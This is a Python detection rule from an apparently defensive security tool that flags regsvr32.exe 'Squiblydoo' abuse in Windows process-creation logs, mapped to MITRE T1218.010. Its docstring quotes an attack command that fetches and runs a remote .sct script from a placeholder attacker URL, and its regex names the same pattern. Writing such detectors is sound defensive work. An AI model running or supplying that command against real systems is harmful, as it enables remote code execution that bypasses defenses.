"""
LOLBin: regsvr32.exe — detects "Squiblydoo" pattern and friends.

regsvr32 normally registers DLLs. Attackers abuse:
  regsvr32 /s /n /u /i:http://attacker/payload.sct scrobj.dll
which proxies remote SCT-script execution through a signed binary.

T1218.010 — System Binary Proxy Execution: Regsvr32
"""

import ntpath
import re
from app.detection.rules.base import DetectionRule, DetectionResult, DetectionContext


class LOLBinRegsvr32Rule(DetectionRule):

    @property
    def name(self):
        return "LOLBin: regsvr32.exe Abuse"

    @property
    def description(self):
        return "Detects regsvr32 abuse for proxied script execution (Squiblydoo)"

    @property
    def event_types(self):
        return ["EventLog"]

    _HIGH_RISK = re.compile(
        r"/i:\s*http[s]?://|scrobj\.dll|/i:\\\\|/i:[a-z]:\\.+\.sct",
        re.IGNORECASE,
    )

    async def evaluate(self, event: dict, context: DetectionContext) -> DetectionResult | None:
        details = event.get("details", {})
        if details.get("event_id") != 4688:
            return None

        process = ntpath.basename((details.get("process_name") or "")).lower()
        if process != "regsvr32.exe":
            return None

        cmd_line = details.get("command_line") or ""
        if not self._HIGH_RISK.search(cmd_line):
            return None

        return DetectionResult(
            rule_name=self.name,
            severity="Critical",
            risk_score=85.0,
            description=f"regsvr32 proxy execution: {cmd_line[:140]}",
            mitre_tactic="Defense Evasion",
            mitre_technique="T1218.010",
            metadata={
                "command_line": cmd_line,
                "parent_process": details.get("parent_process_name"),
                "user": details.get("user"),
                "computer": details.get("computer"),
            },
        )
